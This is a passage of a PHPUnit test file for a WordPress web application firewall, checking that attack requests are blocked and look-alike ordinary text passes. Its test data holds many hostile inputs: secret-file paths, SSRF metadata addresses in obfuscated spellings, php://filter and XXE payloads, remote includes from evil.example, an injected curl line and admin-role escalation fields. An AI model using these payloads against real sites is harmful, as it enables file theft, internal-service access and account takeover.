<?php

declare(strict_types=1);

namespace ShieldX\Tests;

use PHPUnit\Framework\TestCase;
use ShieldX\Security\HardeningSettings;
use ShieldX\Security\MinimalWaf;
use ShieldX\Security\WafSettings;
use ShieldX\Core\RequestCache;

/** Rules for files, internal addresses and WordPress itself: attacks stop, and ordinary requests that look alike pass. */
final class WafFilesWordPressCoverageTest extends TestCase
{
    private const FORM = 'application/x-www-form-urlencoded';
    private const AJAX = '/wp-admin/admin-ajax.php';

    /** @var array<int,mixed> */
    private $globals = [];

    protected function setUp(): void
    {
        $this->globals = [$_SERVER, $_POST, $_GET, $GLOBALS['shieldx_test_options'] ?? []];
    }

    protected function tearDown(): void
    {
        [$_SERVER, $_POST, $_GET, $GLOBALS['shieldx_test_options']] = $this->globals;
        unset($GLOBALS['shieldx_test_home_url']);
        RequestCache::clear();
    }

    /**
     * Reads a request as WordPress and PHP deliver it, and evaluates it in enforce mode.
     *
     * @param string|array<string|int,mixed>|null $body
     * @param array<string,string> $headers
     * @param array<int,array<string,mixed>>|null $rules
     * @return array<string,mixed>
     */
    private function send(string $uri, $body = null, string $type = self::FORM, array $headers = [], ?array $rules = null): array
    {
        $settings = new WafSettings(['mode' => 'enforce']);
        $waf = new MinimalWaf($rules, $settings);
        $body = is_array($body) ? ($type === self::FORM ? http_build_query($body) : (string) json_encode($body)) : $body;
        $server = ['REQUEST_METHOD' => $body === null ? 'GET' : 'POST', 'REQUEST_URI' => $uri, 'QUERY_STRING' => explode('?', $uri, 2)[1] ?? '', 'HTTP_HOST' => 'example.test',
            'REMOTE_ADDR' => '203.0.113.9', 'HTTP_USER_AGENT' => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0', 'HTTP_ACCEPT' => 'text/html,*/*'];
        foreach ($headers as $name => $value) {
            $server['HTTP_' . strtoupper(str_replace('-', '_', $name))] = $value;
        }
        $_POST = [];
        if ($body !== null) {
            $server += ['CONTENT_LENGTH' => (string) strlen($body), 'CONTENT_TYPE' => $type];
            if ($type === self::FORM) {
                parse_str($body, $_POST);
            }
        }
        // WordPress adds slashes to both.
        $_SERVER = $server;
        foreach ([&$_SERVER, &$_POST] as &$list) {
            array_walk_recursive($list, static function (&$value): void {
                $value = addslashes((string) $value);
            });
        }
        unset($list);
        WafFilesRawBodyStream::$body = (string) $body;
        // Load the classes first: only php://input is replaced.
        MinimalWaf::requestFromGlobals($settings, false);
        stream_wrapper_unregister('php');
        stream_wrapper_register('php', WafFilesRawBodyStream::class);
        try {
            $request = MinimalWaf::requestFromGlobals($settings, $waf->needsRequestBody($server['REQUEST_METHOD'], $_SERVER));
        } finally {
            stream_wrapper_restore('php');
        }

        return $waf->evaluate($request);
    }

    /** @param array<string,mixed> $result */
    private static function assertStopped(string $rule, array $result, string $name): void
    {
        self::assertContains($result['action'], ['block', 'challenge'], $name);
        self::assertContains($rule, array_merge($result['blocking_rules'], $result['challenge_rules']), $name);
        self::assertSame([false, []], [$result['budget_exhausted'], $result['pcre_errors']], $name);
    }

    /** @param array<string,mixed> $result */
    private static function assertAllowed(array $result, string $name): void
    {
        self::assertSame(['log', [], false], [$result['action'], $result['blocking_rules'], $result['budget_exhausted']], $name . ' ' . implode(',', $result['rules']));
    }

    /** One value sent as an address, a form, JSON in a form and a JSON body. */
    private function assertValueStops(string $rule, string $name, string $value): void
    {
        self::assertStopped($rule, $this->send('/?' . $name . '=' . $value), 'address ' . $value);
        self::assertStopped($rule, $this->send('/?' . $name . '=' . rawurlencode($value) . '&x=1'), 'encoded address ' . $value);
        self::assertStopped($rule, $this->send(self::AJAX, ['action' => 'get', $name => $value, 'x' => '1']), 'form ' . $value);
        self::assertStopped($rule, $this->send(self::AJAX, ['action' => 'get', 'data' => json_encode([$name => $value])]), 'JSON in a form ' . $value);
        self::assertStopped($rule, $this->send('/wp-json/x/v1/run', ['a' => [$name => $value]], 'application/json'), 'JSON ' . $value);
    }

    public function testFullPathsOfSystemAndSecretFilesAreStopped(): void
    {
        foreach (['/etc//passwd', '/etc/./passwd', '/etc/hosts', '/proc/self/fd/9', '/proc/thread-self/environ', '/var/log/apache2/access.log', '/var/lib/php/sessions/sess_0123', '/home/site/.ssh/id_rsa', '/usr/local/lib/php/pearcmd.php'] as $path) {
            $this->assertValueStops('SX-WAF-CRS-002', 'file', $path);
            self::assertStopped('SX-WAF-CRS-002', $this->send('/', null, '', ['Cookie' => 'a=1; lang=' . $path]), 'cookie ' . $path);
        }
        foreach (['wp-config.php', '/var/www/html/wp-config.php', 'wp-config.php.bak', '/var/www/html/.env', 'wp-content/debug.log', '.htpasswd', '.user.ini', '/x/backup.sql', '/var/www/.git/config'] as $path) {
            $this->assertValueStops('SX-WAF-WP-002', 'file', $path);
            self::assertStopped('SX-WAF-WP-002', $this->send('/', null, '', ['Cookie' => 'tpl=' . $path]), 'cookie ' . $path);
        }
    }

    public function testInternalAddressesAreStoppedInEverySpelling(): void
    {
        foreach (['http://2852039166/latest/', 'http://0xA9FEA9FE/', 'http://0251.0376.0251.0376/', 'http://[::ffff:a9fe:a9fe]/', 'http://[fd00:ec2::254]/', 'http://100.100.100.200/', 'http://168.63.129.16/',
            'http://metadata.goog/', 'http://user@127.0.0.1/', 'http://127.0.0.2/', 'http://127.1/', 'http://2130706433/', 'http://0x7f000001/', 'http://017700000001/', 'http://0/', 'http://[::ffff:127.0.0.1]/',
            'http://169.254.169.254', '//169.254.169.254/x', '169.254.169.254'] as $url) {
            $this->assertValueStops('SX-WAF-CRS-005', 'image', $url);
        }
        foreach (['http://127-0-0-1.sslip.io/', 'http://localtest.me/', 'dict://192.168.0.5:11211/stats', 'http://127.0.0.1:8080/'] as $url) {
            $this->assertValueStops('SX-WAF-CRS-005', 'url', $url);
        }
        foreach (['opts[url]', 'url[]', 'url%5B%5D'] as $name) {
            self::assertStopped('SX-WAF-CRS-005', $this->send(self::AJAX, $name . '=http://10.0.0.1/'), $name);
        }
        self::assertStopped('SX-WAF-CRS-005', $this->send('/wp-json/x/v1/run', ['url' => ['http://127.0.0.1:8080/']], 'application/json'), 'JSON list');
    }

    public function testStreamsAndRemoteFilesAreStopped(): void
    {
        foreach (['php://filter/convert.base64-encode/resource=wp-load', 'php://input', 'phar://uploads/a.jpg', 'compress.zlib:///var/www/html/index.html'] as $value) {
            $this->assertValueStops('SX-WAF-CRS-010', 'page', $value);
            self::assertStopped('SX-WAF-CRS-010', $this->send('/?page=%20' . $value), 'space before ' . $value);
        }
        foreach (['<!DOCTYPE a [<!ENTITY x SYSTEM "php://filter/resource=/x">]><a>&x;</a>', '<a><xi:include href="php://filter/resource=/x"/></a>'] as $xml) {
            self::assertStopped('SX-WAF-CRS-010', $this->send('/x', $xml, 'text/xml'), $xml);
        }
        foreach (['lang=http://evil.example/s', 'tpl=http://198.51.100.7/s', 'page=http://198.51.100.7/s', 'page=ftp://198.51.100.7/s.txt', 'page=//198.51.100.7/s.php', 'page=\\\\198.51.100.7\\share\\s.php'] as $query) {
            self::assertStopped('SX-WAF-CRS-010', $this->send('/?' . $query), $query);
            self::assertStopped('SX-WAF-CRS-010', $this->send(self::AJAX, 'action=render&' . $query), $query);
        }
        self::assertStopped('SX-WAF-CRS-010', $this->send('/wp-json/gutenkit/v1/install-active-plugin', ['plugin' => 'https://files.example/pkg.zip']), 'GutenKit');
        self::assertStopped('SX-WAF-CRS-010', $this->send('/?rest_route=/gutenkit/v1/install-active-plugin', ['plugin' => 'https://files.example/pkg.zip']), 'GutenKit, other address');
        self::assertStopped('SX-WAF-CRS-010', $this->send('/wp-json/hc/v1/themehunk-import', ['params' => ['plugin' => ['wp-query-console' => 'x']]], 'application/json'), 'Hunk Companion');
        self::assertStopped('SX-WAF-CRS-010', $this->send(self::AJAX, ['action' => 'alone_import_pack_install_plugin', 'data' => ['plugin_slug' => 'pkg']]), 'Alone theme');
    }

    public function testProbesForLeftoverFilesAreRecognised(): void
    {
        foreach (['/phpinfo.php', '/adminer-4.8.1.php', '/installer.php', '/installer-backup.php', '/.svn/entries', '/.DS_Store', '/composer.json', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', '/www.zip', '/site.tar.gz',
            '/wp-content/ai1wm-backups/site.wpress', '/wp-config.old', '/wp-config.txt', '/.htpasswd', '/backup.rar', '/.aws/credentials', '/.ssh/id_rsa', '/error_log'] as $path) {
            self::assertStopped('SX-WAF-WP-002', $this->send($path), $path);
        }
        foreach (['/wp-content/uploads//shell.php', '/wp-content//uploads/2026/shell.php', '/wp-content/uploads/shell.pht'] as $path) {
            self::assertStopped('SX-WAF-WP-CS-001', $this->send($path), $path);
        }
        foreach (['/wp-admin//install.php', '/wp-admin/./install.php', '/wp-admin/setup-config.php', '/?author=,1', '/?author=%201', '/?rest_route=/wp/v2/users', '/index.php?rest_route=%2Fwp%2Fv2%2Fusers%2F1'] as $path) {
            self::assertStopped('SX-WAF-WP-003', $this->send($path), $path);
        }
    }

    public function testXmlRpcSettingDecidesAboutTheEndpointButNeverAboutAmplification(): void
    {
        $call = static function (string $name): string {
            return '<?xml version="1.0"?><methodCall><methodName>' . $name . '</methodName><params><param><value><string>pingback.ping and system.multicall explained</string></value></param></params></methodCall>';
        };
        foreach (['allow' => ['block_xmlrpc' => false], 'trusted' => ['block_xmlrpc' => true, 'allow_jetpack_xmlrpc' => true], 'block' => ['block_xmlrpc' => true]] as $mode => $settings) {
            $GLOBALS['shieldx_test_options'][HardeningSettings::OPTION_NAME] = $settings;
            RequestCache::clear();
            self::assertSame($mode, HardeningSettings::fromWordPress()->xmlRpcMode());
            foreach (['wp.getUsersBlogs', 'wp.newPost', 'system.listMethods'] as $name) {
                $result = $this->send('/xmlrpc.php', $call($name), 'text/xml');
                $mode === 'allow' ? self::assertAllowed($result, $name) : self::assertStopped('SX-WAF-WP-003', $result, $mode . ' ' . $name);
            }
            foreach (['system.multicall', ' pingback.ping ', 'system&#46;multicall', '<![CDATA[system.multi]]><![CDATA[call]]>', 'system.multi<!-- x -->call', 'pingback.pi<?x y?>ng', '<b/>system.multicall'] as $name) {
                self::assertStopped('SX-WAF-WP-004', $this->send('/xmlrpc.php', $call($name), 'text/xml'), $mode . ' ' . $name);
            }
        }
    }

    public function testAdministratorRolesAndOptionsAreStoppedInOtherSpellings(): void
    {
        foreach (['user_role=administrator', 'new_role=Administrator', 'user[role]=administrator', 'data[role]=administrator', 'role[]=administrator', 'roles[]=administrator', 'wp_capabilities[administrator]=on',
            'wp_capabilities[administrator]=2', 'meta[wp_capabilities][administrator]=1', 'data=a:1:{s:13:"administrator";b:1;}', 'meta_key=wp_capabilities&meta_value=a:1:{s:13:"administrator";b:1;}', 'wp_user_level=10'] as $fields) {
            self::assertStopped('SX-WAF-WP-007', $this->send(self::AJAX, 'action=register&email=x@x.example&password=Pw1&' . $fields), $fields);
        }
        self::assertStopped('SX-WAF-WP-007', $this->send(self::AJAX, ['email' => 'x@x.example', 'roles' => ['administrator']], 'application/json'), 'JSON roles');
        self::assertStopped('SX-WAF-WP-007', $this->send(self::AJAX, ['user_role' => 'administrator'], 'application/json'), 'JSON role');
        foreach (['data[option_name]=default_role', 'setting_name=users_can_register', 'option=users_can_register', 'options[users_can_register]=1', 'option_name=wp_user_roles'] as $fields) {
            self::assertStopped('SX-WAF-WP-008', $this->send(self::AJAX, 'action=save&' . $fields), $fields);
        }
    }

    public function testScannersAreRecognisedByTheirRealNames(): void
    {
        foreach (['DirBuster-1.0-RC1 (http://www.owasp.org/index.php/Category:OWASP_DirBuster_Project)', 'Fuzz Faster U Fool v2.1.0', 'feroxbuster/2.10.4', 'Wfuzz/3.1.0', 'WhatWeb/0.5.5', 'dirsearch', 'masscan-ng/1.3',
            'Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)', 'WPScan v3.8.22 (https://wpscan.com/wordpress-security-scanner)', 'Mozilla/5.00 (Nikto/2.1.6) (Evasions:None)'] as $agent) {
            self::assertStopped('SX-WAF-WP-001', $this->send('/', null, '', ['User-Agent' => $agent]), $agent);
        }
        self::assertStopped('SX-WAF-WP-001', $this->send('/', null, '', ['Acunetix-Product' => 'WVS/13 (Acunetix Web Vulnerability Scanner)']), 'Acunetix header');
        foreach ([['Referer' => 'https://example.test/blog/nuclei/'], ['Referer' => 'https://example.test/?s=wpscan'], ['Cookie' => 'last_search=nikto; a=1'], ['X-Original-URL' => '/blog/nuclei/'],
            ['User-Agent' => 'WordPress/6.8; https://nuclei.example'], ['User-Agent' => 'python-requests/2.32'], ['Origin' => 'file://', 'Referer' => 'file:///android_asset/www/index.html'],
            ['Referer' => 'https://example.test/?s=wp-config.php'], ['Cookie' => 'last_path=/var/logistics/page; back=/home/user/.ssh-keys-howto; redirect=%2Fetc%2F']] as $headers) {
            self::assertAllowed($this->send('/', null, '', $headers), (string) json_encode($headers));
        }
    }

    public function testOrdinaryTextsThatNameAnAttackPass(): void
    {
        foreach (['Please disable system.multicall in xmlrpc', 'pingback.ping is abused', 'Read php://input instead of $_POST', 'use $body = "php://input"; to read', 'The metadata service is at 169.254.169.254',
            'Edit wp-config.php and the .env file', 'wp-config.php', "Which file?\nwp-config.php\nor functions.php?", "My settings:\nerror_log=/var/log/php_errors.log\nis that right?", '/var/log/nginx/error.log shows nothing',
            'Add the line to /etc/hosts then restart nginx', 'My url: http://localhost:8080/ is blank', 'http://localhost:8080/ gives me a blank page', 'My role: Administrator at a school', 'Ich suche /var/log auf dem Server',
            '¿Dónde está wp-config.php?', '请问 wp-config.php 在哪里？', 'فایل wp-config.php کجاست؟', 'Di mana file wp-config.php?'] as $text) {
            self::assertAllowed($this->send('/wp-comments-post.php', ['comment' => $text, 'author' => 'Bob', 'email' => 'bob@example.com', 'url' => 'https://bob.example', 'comment_post_ID' => '12']), 'comment ' . $text);
            self::assertAllowed($this->send(self::AJAX, ['action' => 'send_form', 'form_fields' => ['email' => 'a@example.com', 'message' => $text]]), 'form ' . $text);
            self::assertAllowed($this->send('/wp-json/x/v1/form', ['email' => 'a@example.com', 'message' => $text], 'application/json'), 'JSON ' . $text);
        }
        $post = ['title' => 'wp-config.php', 'content' => "<!-- wp:paragraph --><p>Open http://localhost:8080/ . Logs: /var/log/apache2/error.log. Use php://input, disable <code>system.multicall</code> at 169.254.169.254.</p><!-- /wp:paragraph -->"
            . "<pre><code>/etc/hosts\n127.0.0.1 a.test</code></pre>"];
        self::assertAllowed($this->send('/wp-json/wp/v2/posts/12', $post, 'application/json'), 'block editor');
    }

    public function testCodeThatRunsTheRequestBodyIsStopped(): void
    {
        foreach (["require 'php://input';", 'include_once("php://input")', "{include file='php://input'}", '<file>php://input</file>', '<?xml version="1.0"?><a><x>php://input</x></a>', 'a,php://input'] as $value) {
            $this->assertValueStops('SX-WAF-CRS-010', 'tpl', $value);
        }
        foreach (['<code>php://input</code>', '<p>php://input</p>', 'You can include php://input only when allowed', 'I require php://input here', "Use file_get_contents('php://input') to read JSON"] as $text) {
            self::assertAllowed($this->send(self::AJAX, ['action' => 'send_form', 'message' => $text]), 'form ' . $text);
            self::assertAllowed($this->send('/wp-json/x/v1/form', ['message' => $text], 'application/json'), 'JSON ' . $text);
        }
    }

    /** Shops keep the address of a search in a cookie, and some servers repeat it in a header. The next pages must stay open. */
    public function testASearchThatIsAllowedDoesNotBlockTheNextPages(): void
    {
        foreach (['What is 169.254.169.254 used for?', 'read php://input in PHP', 'php://input explained', 'php://input', 'Is metadata.google.internal blocked', 'what is phar://'] as $search) {
            $address = 'https://example.test/?s=' . urlencode($search);
            self::assertAllowed($this->send('/?s=' . urlencode($search)), 'search ' . $search);
            self::assertAllowed($this->send('/shop/', null, '', ['Cookie' => 'a=1; sbjs_session=' . rawurlencode('pgs=2|||cpg=' . $address) . '; b=2']), 'shop cookie ' . $search);
            self::assertAllowed($this->send('/shop/', null, '', ['X-Original-URL' => '/?s=' . urlencode($search)]), 'header ' . $search);
        }
        foreach (['What is 169.254.169.254 used for?', 'read php://input in PHP', 'php://input explained'] as $search) {
            self::assertAllowed($this->send('/shop/', null, '', ['Cookie' => 'last_search=' . rawurlencode($search)]), 'cookie ' . $search);
        }
        foreach (['u=http://169.254.169.254/latest/', 'u=169.254.169.254', 'u={"u":"http://metadata.google.internal/"}', 'u=a:1:{s:1:"u";s:15:"169.254.169.254";}'] as $cookie) {
            self::assertStopped('SX-WAF-CRS-005', $this->send('/', null, '', ['Cookie' => 'a=1; u=' . rawurlencode(substr($cookie, 2)) . '; b=2']), $cookie);
        }
        foreach (['php://filter/convert.base64-encode/resource=index.php', 'phar://./wp-content/uploads/a.jpg', 'php://input', '{"u":"php://input"}', 'a:1:{s:1:"u";s:11:"php://input";}', 'expect://id', 'data://text/plain;base64,AAAA', "include 'php://input';"] as $value) {
            self::assertStopped('SX-WAF-CRS-010', $this->send('/', null, '', ['Cookie' => 'a=1; u=' . rawurlencode($value) . '; b=2']), 'cookie ' . $value);
        }
        foreach (['php://filter/resource=index.php', 'php://input', 'phar://a/b'] as $value) {
            self::assertStopped('SX-WAF-CRS-010', $this->send('/', null, '', ['Accept-Language' => 'en', 'X-Template' => $value]), 'header ' . $value);
        }
    }

    /** A plugin can read a field from the address or from the form. A harmless one must not hide the other. */
    public function testAHarmlessFieldDoesNotHideAnotherFieldFromAVirtualPatch(): void
    {
        $attack = 'page=..%2F..%2Fx';
        $rule = ['id' => 'SX-VP-TEST.001', 'category' => 'virtual_patch', 'severity' => 'high', 'score' => 100, 'patterns' => ['~(?:^|&)page=[^&]*\.\./~i'], 'action' => 'block'];
        foreach ([['query_string', 'GET'], ['body', 'POST']] as [$field, $method]) {
            $rules = array_merge([['fields' => [$field], 'methods' => [$method]] + $rule], MinimalWaf::defaultRules());
            self::assertStopped('SX-VP-TEST.001', $this->send('/?' . $attack, 'page=ok', self::FORM, [], $rules), $field . ', attack in the address');
            self::assertStopped('SX-VP-TEST.001', $this->send('/?page=ok', $attack, self::FORM, [], $rules), $field . ', attack in the form');
            self::assertAllowed($this->send('/?page=ok', 'page=fine', self::FORM, [], $rules), $field . ', no attack');
            $get = ['method' => 'GET', 'uri' => '/?' . $attack, 'query_string' => $attack, 'content_type' => self::FORM, 'body' => 'page=ok', 'user_agent' => 'x', 'headers' => []];
            self::assertStopped('SX-VP-TEST.001', (new MinimalWaf($rules, new WafSettings(['mode' => 'enforce'])))->evaluate($get), $field . ', GET with a form');
        }
    }

    /** The quick check of a rule must not skip a text that its pattern matches. */
    public function testQuickChecksCoverTheSpellingsOfTheirPatterns(): void
    {
        self::assertStopped('SX-WAF-CRS-010', $this->send('/wp-json/x/v1/run', '{"include ":"https://example.test/example"}', 'application/json'), 'name with a space');
        foreach (['http://10.0.0.5/', 'http://[::1]/', 'http://2130706433:80/', 'https://0x7f000001/', 'http://localhost/a', 'http://127.0.0.1.nip.io/', 'http://\example.com@127.0.0.1/'] as $url) {
            self::assertStopped('SX-WAF-CRS-005', $this->send('/wp-json/x/v1/run', (string) json_encode(['url' => $url]), 'application/json'), $url);
        }
        $needs = array_column(MinimalWaf::defaultRules(), 'needs', 'id')['SX-WAF-CRS-005'];
        self::assertSame(0, preg_match($needs, '{\"custom_css\":\"a:before{content:\\\\\"\\\\201C\\\\\"}\"}'), 'a code in a style needs no further check');
    }

    public function testOrdinaryAddressesAndFormsPass(): void
    {
        foreach (['/?s=wp-config.php', '/?s=.env+file', '/?s=system.multicall', '/?s=debug.log', '/?s=/etc/hosts', '/?s=php://input+example', '/wp-json/wp/v2/search?search=wp-config.php', '/shop/?author=orwell-1984', '/blog/nuclei/',
            '/downloads/site.zip', '/wp-content/uploads/2026/12/www.zip', '/wp-content/plugins/x/info.php', '/blog/how-to-edit-wp-config/', '/blog/wp-config-backup/', '/.well-known/security.txt', '/wp-json/wp/v2/users/me?context=edit',
            '/?page=https://example.com/about', '/?view=https://example.com/a', '/?lang=en&theme=dark&layout=grid', '/?url=https://1.1.1.1/dns', '/?url=https://user@example.com/', '/?url=https://2026.example.com/12/',
            '/?url=http://[2001:db8::1]/', '/?url=https://example.com/?ip=127.0.0.1', '/?next=http://localhost:3000', '/wp-login.php?redirect_to=http%3A%2F%2Flocalhost%3A8080%2Fwp-admin%2F'] as $uri) {
            self::assertAllowed($this->send($uri), $uri);
        }
        foreach (['action=um_get_members&roles[]=administrator', 'action=elementor_pro_forms_send_form&form_fields[role]=Administrator&form_fields[email]=a@b.example', 'action=search&role=subscriber', 'action=game&user_level=10',
            'action=save&option=home', 'action=save&image=data:image/png;base64,iVBORw0KGgo='] as $body) {
            self::assertAllowed($this->send(self::AJAX, $body), $body);
        }
        self::assertAllowed($this->send('/wp-comments-post.php', ['comment' => 'halo', 'author' => 'Budi', 'url' => 'http://081234567890']), 'a phone number as website');
        self::assertAllowed($this->send('/wp-login.php', ['log' => 'ann', 'pwd' => 'x', 'redirect_to' => 'http://192.168.1.50/wp-admin/']), 'site in a local network');
        self::assertAllowed($this->send('/?wc-ajax=checkout', ['billing_first_name' => 'Ann', 'billing_address_1' => '127 Main St', 'order_comments' => 'Door 0/1', '_wp_http_referer' => '/?wc-ajax=update_order_review']), 'checkout');
    }

    public function testTheEditorsUserListPassesWithEveryKindOfAddress(): void
    {
        foreach (['/?rest_route=%2Fwp%2Fv2%2Fusers&per_page=100', '/?rest_route=/wp/v2/users', '/wp-json/wp/v2/users?who=authors'] as $uri) {
            $request = ['uri' => $uri, 'path' => '/', 'query_string' => explode('?', $uri, 2)[1], 'user_agent' => 'Mozilla/5.0', 'method' => 'GET'];
            $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
            self::assertContains('SX-WAF-WP-003', $waf->evaluate($request)['rules'], $uri);
            self::assertSame([], $waf->evaluate($request + ['signed_in_editor' => true])['rules'], $uri);
        }
    }

    public function testAnAttributeCannotHideTheMethodName(): void
    {
        foreach (['<methodName a=">">system.multicall</methodName>', "<methodName a='>'>pingback.ping</methodName>", '<methodName a=">"><![CDATA[system.multi]]>call</methodName>', "<methodName\n>system.multicall</methodName >"] as $name) {
            self::assertStopped('SX-WAF-WP-004', $this->send('/xmlrpc.php', '<?xml version="1.0"?><methodCall>' . $name . '<params/></methodCall>', 'text/xml'), $name);
        }
    }

    public function testStreamsWithAPathAreStoppedInsideTexts(): void
    {
        foreach (['php://filter/convert.base64-encode/resource=index', 'phar://uploads/a.jpg'] as $stream) {
            foreach (['[inc file="' . $stream . '"]', "{include file='" . $stream . "'}", "<style>@font-face{font-family:x;src:url('" . $stream . "')}</style>", '<style>a{b:url(' . $stream . ')}</style>', "http://a.example/x\n" . $stream, '"' . $stream . '"'] as $text) {
                self::assertStopped('SX-WAF-CRS-010', $this->send(self::AJAX, ['action' => 'render', 'html' => $text]), $text);
            }
            foreach (['<r><file>' . $stream . '</file></r>', '<r><file><![CDATA[' . $stream . ']]></file></r>'] as $xml) {
                self::assertStopped('SX-WAF-CRS-010', $this->send('/x', $xml, 'text/xml'), $xml);
            }
            foreach (['s=', 'q=', 'load=a,'] as $field) {
                self::assertStopped('SX-WAF-CRS-010', $this->send('/?' . $field . $stream), $field . $stream);
            }
        }
        self::assertStopped('SX-WAF-CRS-010', $this->send(self::AJAX, ['action' => 'pdf', 'html' => '<object data="file:///srv/app/x">']), 'file in an object');
        foreach (['The phar:// and zip:// wrappers are old', 'use "php://input" or php://stdin here', 'The wrapper php://filter reads a file', 'Is phar://a.phar safe?'] as $text) {
            self::assertAllowed($this->send('/wp-comments-post.php', ['comment' => $text, 'author' => 'Bob', 'email' => 'b@b.example']), $text);
        }
    }

    public function testMoreSpellingsOfInternalAddressesAreStopped(): void
    {
        foreach (['http://[0:0:0:0:0:ffff:127.0.0.1]/', 'http://[0:0:0:0:0:ffff:7f00:1]/', 'http://[0:0:0:0:0:ffff:a9fe:a9fe]/latest/', 'http://169.254.43518/', 'http://169.16689662/', 'http://0251.254.169.254/', 'http://10.1/', 'http://169.0376.0251.0376/',
            'http://foo.169.254.169.254.nip.io/latest/', 'http:169.254.169.254/', '"169.254.169.254"', 'a.example,169.254.169.254', '169.254.169.254:80/latest'] as $value) {
            self::assertStopped('SX-WAF-CRS-005', $this->send('/?image=' . rawurlencode($value)), 'address ' . $value);
            self::assertStopped('SX-WAF-CRS-005', $this->send(self::AJAX, ['action' => 'get', 'image' => $value]), 'form ' . $value);
        }
        foreach (["8.8.8.8\ncurl 169.254.169.254/", "a.example\n169.254.169.254"] as $value) {
            self::assertStopped('SX-WAF-CRS-005', $this->send(self::AJAX, ['action' => 'ping', 'host' => $value]), $value);
        }
        foreach (['http://2130706434:8080/', 'http://017700000002/x', 'http://10-0-0-5.sslip.io/', 'http://app.192.168.1.4.nip.io/'] as $value) {
            self::assertStopped('SX-WAF-CRS-005', $this->send('/?url=' . rawurlencode($value)), $value);
        }
    }

    public function testPhoneNumbersPublicTestNamesAndHomeNetworksPass(): void
    {
        foreach (['0123456789', '01234567890', '2135551234', '2145551234', '01771234567', '0177123456', '0125551234', '021.555.1234', '012.345.6789'] as $phone) {
            self::assertAllowed($this->send('/wp-comments-post.php', ['comment' => 'Nice post', 'author' => 'Budi', 'email' => 'b@b.example', 'url' => 'http://' . $phone]), 'comment ' . $phone);
            self::assertAllowed($this->send(self::AJAX, ['action' => 'lead', 'website' => 'https://' . $phone . '/']), 'website ' . $phone);
        }
        self::assertAllowed($this->send('/?url=https://203-0-113-7.sslip.io/'), 'public test name');
        foreach (['ftp://192.168.1.4/share is our NAS', 'See gopher://localhost for fun', 'http://127.0.0.2/', 'Route 169.254.169.254/32 to the firewall', "Blocked:\nthe address 169.254.169.254, why?", 'Ping 8.8.8.8, 169.254.169.254, 1.1.1.1'] as $text) {
            self::assertAllowed($this->send('/wp-comments-post.php', ['comment' => $text, 'author' => 'A', 'email' => 'a@b.example']), 'comment ' . $text);
            self::assertAllowed($this->send('/wp-json/contact/v1/send', ['name' => 'A', 'message' => $text], 'application/json'), 'JSON ' . $text);
            self::assertAllowed($this->send('/?wc-ajax=checkout', ['billing_first_name' => 'A', 'order_comments' => $text]), 'checkout ' . $text);
            self::assertAllowed($this->send('/?s=' . rawurlencode($text)), 'search ' . $text);
        }
    }

    public function testFileNamesAreOrdinaryAnswersAndReports(): void
    {
        foreach (['.htaccess', 'wp-config.php', '.env', '/etc/hosts', '/var/log/nginx/error.log', '/etc/nginx/nginx.conf', 'logs/debug.log'] as $name) {
            foreach ([['bbp_reply_content' => $name, 'bbp_topic_tags' => $name], ['wpforms' => ['fields' => ['1' => 'Ann', '3' => $name]]], ['form_fields' => ['field_ab12' => $name]], ['input_3' => $name],
                ['answer' => $name], ['msg' => $name], ['text' => $name, 'note' => $name, 'description' => $name], ['aslp' => $name], ['your_subject' => $name]] as $form) {
                self::assertAllowed($this->send(self::AJAX, ['action' => 'send'] + $form), (string) json_encode($form));
            }
            self::assertAllowed($this->send('/wp-json/chat/v1/messages', ['messages' => [['role' => 'user', 'content' => $name]]], 'application/json'), 'chat ' . $name);
            self::assertAllowed($this->send('/', null, '', ['Cookie' => 'last_search=' . rawurlencode($name) . '; a=1']), 'cookie ' . $name);
        }
        $push = ['ref' => 'refs/heads/main', 'commits' => [['id' => 'a1', 'message' => 'Update', 'added' => ['sql/install.sql', '.env.example'], 'modified' => ['.htaccess', 'wp-config.php'], 'removed' => ['db/schema.sql']]]];
        self::assertAllowed($this->send('/wp-json/deploy/v1/push', $push, 'application/json'), 'deployment');
        self::assertAllowed($this->send('/?deploy-hook&token=ab', ['payload' => json_encode($push)]), 'deployment as a form');
        self::assertAllowed($this->send('/wp-json/activity/v1/import', ['events' => [['file' => 'wp-config.php', 'change' => 'modified']]], 'application/json'), 'file report');
        foreach (['file[]', 'opts[tpl]', 'log_file', 'templatePath', 'page', 'download'] as $field) {
            self::assertStopped('SX-WAF-WP-002', $this->send(self::AJAX, 'action=get&' . $field . '=/var/www/html/.env'), $field);
            self::assertStopped('SX-WAF-CRS-002', $this->send(self::AJAX, 'action=get&' . $field . '=/etc/hosts'), $field);
        }
    }

    public function testAddressesOfThisSiteAndOfPagesPassInPageAndThemeFields(): void
    {
        foreach (['theme=https://cdn.example/t.css', 'skin=https://cdn.example/skin.json', 'layout=https://a.example/l.json', 'module=https://learn.example/m/1', 'lang=https://example.test/de/', 'language=https://example.test/de/'] as $query) {
            self::assertAllowed($this->send('/?' . $query), $query);
            self::assertAllowed($this->send(self::AJAX, 'action=x&' . $query), $query);
        }
        foreach (['theme=https://evil.example/shell.txt', 'module=http://198.51.100.7/s', 'lang=http://example.test@evil.example/s', 'lang=http://example.test.evil.example/s'] as $query) {
            self::assertStopped('SX-WAF-CRS-010', $this->send('/?' . $query), $query);
        }
        $GLOBALS['shieldx_test_home_url'] = 'http://203.0.113.10';
        self::assertAllowed($this->send('/contact/', ['name' => 'Ann', 'message' => 'Hello', 'page' => 'http://203.0.113.10/contact/']), 'site on a bare address');
        self::assertAllowed($this->send('/?page=http%3A%2F%2F203.0.113.10%2Fshop%2F'), 'site on a bare address');
        self::assertAllowed($this->send(self::AJAX, ['action' => 'lead', 'page' => 'http://192.168.1.10/contact/']), 'home network');
        self::assertStopped('SX-WAF-CRS-010', $this->send('/?page=http://203.0.113.101/s'), 'another address');
        self::assertStopped('SX-WAF-CRS-010', $this->send('/?page=http://203.0.113.10/wp-content/uploads/x.txt'), 'uploaded text file');
    }

    public function testRoleFiltersAndJobTitlesPass(): void
    {
        foreach (['action=members_filter&id=5&roles[]=administrator', 'action=members_filter&name=&roles[]=administrator&roles[]=editor', 'action=members_filter&email=&roles[]=administrator', 'action=bp_filter&user_role=administrator&page=1',
            'action=lead&contact[role]=Administrator&contact[email]=a@b.example', 'action=lead&data[role]=Administrator&data[company]=Acme', 'action=lead&user_role=Administrator&company=School', 'action=g&player_user_level=9',
